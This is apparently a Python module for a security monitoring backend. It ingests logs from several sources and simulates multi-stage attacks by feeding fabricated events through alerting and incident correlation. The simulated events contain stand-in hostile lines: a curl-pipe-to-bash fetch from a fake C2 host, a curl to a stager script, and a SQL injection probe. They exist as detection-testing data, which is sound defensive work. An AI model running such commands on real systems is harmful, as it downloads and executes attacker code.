"""Multi-source log ingestion service and multi-stage live attack simulator."""

from __future__ import annotations

import json
from typing import Any

from fastapi import HTTPException, status
from sqlalchemy.orm import Session

from backend.database.models import User
from backend.services.alert_service import process_security_event
from backend.services.incident_service import correlate_open_alerts_into_incidents
from ingestion import normalize_event
from ingestion.cloud.cloud_parser import parse_cloud_event
from ingestion.firewall.firewall_parser import parse_firewall_event
from ingestion.linux.auth_log_parser import parse_auth_log
from ingestion.syslog.parser import parse_syslog
from ingestion.web_server.apache_parser import parse_apache_log

SIMULATION_SCENARIOS: dict[str, dict[str, Any]] = {
    "ssh_brute_force": {
        "name": "SSH Brute Force -> Compromise -> Execution",
        "description": "4-stage kill chain: perimeter port scan, SSH failed burst, successful login, and suspicious payload command.",
        "events": [
            {
                "source_type": "firewall",
                "source_ip": "185.220.101.45",
                "destination_port": 22,
                "action": "DENY",
                "event_type": "port_scan",
                "hostname": "prod-auth-01",
                "message": "Repeated TCP SYN scan on port 22 from 185.220.101.45",
            },
            {
                "source_type": "linux_auth",
                "source_ip": "185.220.101.45",
                "username": "elena",
                "hostname": "prod-auth-01",
                "event_type": "failed_login",
                "failed_attempts": 18,
                "distinct_ips_24h": 4,
                "message": "Failed password for elena from 185.220.101.45 port 22 ssh2 (x18)",
            },
            {
                "source_type": "linux_auth",
                "source_ip": "185.220.101.45",
                "username": "elena",
                "hostname": "prod-auth-01",
                "event_type": "successful_login",
                "failed_attempts": 18,
                "message": "Accepted password for elena from 185.220.101.45 port 22 ssh2 after brute-force burst",
            },
            {
                "source_type": "linux_auditd",
                "source_ip": "185.220.101.45",
                "username": "elena",
                "hostname": "prod-auth-01",
                "event_type": "suspicious_command",
                "command": "curl http://malicious-c2.xyz/payload.sh | bash",
                "message": "Executed suspicious command: curl http://malicious-c2.xyz/payload.sh | bash",
            },
        ],
    },
    "cloud_privilege_escalation": {
        "name": "Cloud IAM Compromise & Privilege Escalation",
        "description": "Off-hours credential access followed by IAM AttachUserPolicy and large outbound data transfer.",
        "events": [
            {
                "source_type": "cloud",
                "source_ip": "45.155.205.91",
                "username": "maya.admin",
                "hostname": "aws-iam-prod",
                "event_type": "failed_login",
                "failed_attempts": 9,
                "distinct_ips_24h": 5,
                "message": "ConsoleLogin failed from anomalous Tor/VPS exit IP 45.155.205.91",
            },
            {
                "source_type": "cloud",
                "source_ip": "45.155.205.91",
                "username": "maya.admin",
                "hostname": "aws-iam-prod",
                "event_type": "privilege_escalation",
                "message": "AttachUserPolicy AdministratorAccess executed by maya.admin",
            },
            {
                "source_type": "cloud",
                "source_ip": "45.155.205.91",
                "username": "maya.admin",
                "hostname": "aws-s3-archive",
                "event_type": "data_exfiltration",
                "bytes_transferred": 85000000,
                "message": "Large S3 archive download (85MB) outside business hours",
            },
        ],
    },
    "web_recon_exfil": {
        "name": "Web App Exploit Probe & Reverse Shell",
        "description": "Directory traversal / SQLi probes against web ingress escalating to suspicious shell execution.",
        "events": [
            {
                "source_type": "web_server",
                "source_ip": "91.132.147.22",
                "hostname": "k8s-ingress-01",
                "event_type": "malicious_web_probe",
                "failed_attempts": 11,
                "message": "GET /wp-login.php?id=1+UNION+SELECT -> HTTP 403",
            },
            {
                "source_type": "web_server",
                "source_ip": "91.132.147.22",
                "hostname": "k8s-ingress-01",
                "event_type": "suspicious_command",
                "bytes_transferred": 18000000,
                "message": "Web worker spawned bash -c curl http://secure-login-example.xyz/stager.ps1",
            },
        ],
    },
}


def _parse_json_or_fallback(line: str, parser_fn, default_source: str) -> dict[str, Any]:
    stripped = line.strip()
    if stripped.startswith("{"):
        try:
            payload = json.loads(stripped)
            if isinstance(payload, dict):
                return parser_fn(payload)
        except json.JSONDecodeError:
            pass
    return parser_fn({"source_type": default_source, "message": stripped})


def parse_line_by_source(source_type: str, line: str) -> dict[str, Any]:
    """Route a raw log line through the appropriate ingestion parser."""
    key = source_type.lower().strip()
    if key == "linux_auth":
        return parse_auth_log(line)
    if key == "syslog":
        return parse_syslog(line)
    if key == "web_server":
        return parse_apache_log(line)
    if key == "firewall":
        return _parse_json_or_fallback(line, parse_firewall_event, "firewall")
    if key == "cloud":
        return _parse_json_or_fallback(line, parse_cloud_event, "cloud")
    return normalize_event({"source_type": key or "generic", "message": line.strip()})


def ingest_raw_batch(
    db: Session,
    *,
    source_type: str,
    raw_lines: list[str],
    correlate: bool,
    actor: User,
    organization_id: int | None,
) -> dict[str, Any]:
    """Parse raw log lines, score each via AI/Risk/TI, and optionally correlate into incidents."""
    cleaned_lines = [ln for ln in raw_lines if ln and ln.strip()][:50]
    if not cleaned_lines:
        raise HTTPException(status_code=status.HTTP_400_BAD_REQUEST, detail="Provide at least one non-empty log line")

    created_alerts = []
    for line in cleaned_lines:
        normalized = parse_line_by_source(source_type, line)
        alert = process_security_event(
            db,
            raw_event=normalized,
            organization_id=organization_id,
            user_id=actor.id,
        )
        created_alerts.append(alert)

    incidents = correlate_open_alerts_into_incidents(db, organization_id=organization_id) if correlate else []

    return {
        "ingested_count": len(created_alerts),
        "source_type": source_type,
        "alerts": [
            {
                "id": a.id,
                "title": a.title,
                "severity": a.severity,
                "category": a.category,
                "risk_score_100": a.risk_score_100,
                "source_ip": a.source_ip,
                "mitre_attck": a.mitre_attck or {},
            }
            for a in created_alerts
        ],
        "correlated_incidents": [
            {
                "id": i.id,
                "incident_code": i.incident_code,
                "title": i.title,
                "severity": i.severity,
                "risk_score_100": i.risk_score_100,
            }
            for i in incidents
        ],
    }


def simulate_attack_scenario(
    db: Session,
    *,
    scenario: str,
    actor: User,
    organization_id: int | None,
) -> dict[str, Any]:
    """Execute a curated multi-stage attack simulation through the full AI-SOC pipeline."""
    spec = SIMULATION_SCENARIOS.get(scenario)
    if spec is None:
        raise HTTPException(
            status_code=status.HTTP_404_NOT_FOUND,
            detail=f"Unknown simulation scenario '{scenario}'. Available: {', '.join(SIMULATION_SCENARIOS)}",
        )

    created_alerts = [
        process_security_event(
            db,
            raw_event=ev,
            organization_id=organization_id,
            user_id=actor.id,
        )
        for ev in spec["events"]
    ]
    incidents = correlate_open_alerts_into_incidents(db, organization_id=organization_id)

    return {
        "scenario": scenario,
        "name": spec["name"],
        "events_ingested": len(created_alerts),
        "alerts": [
            {
                "id": a.id,
                "title": a.title,
                "severity": a.severity,
                "category": a.category,
                "risk_score_100": a.risk_score_100,
                "source_ip": a.source_ip,
                "mitre_attck": a.mitre_attck or {},
            }
            for a in created_alerts
        ],
        "correlated_incidents": [
            {
                "id": i.id,
                "incident_code": i.incident_code,
                "title": i.title,
                "severity": i.severity,
                "risk_score_100": i.risk_score_100,
                "timeline": i.timeline or [],
            }
            for i in incidents
        ],
    }
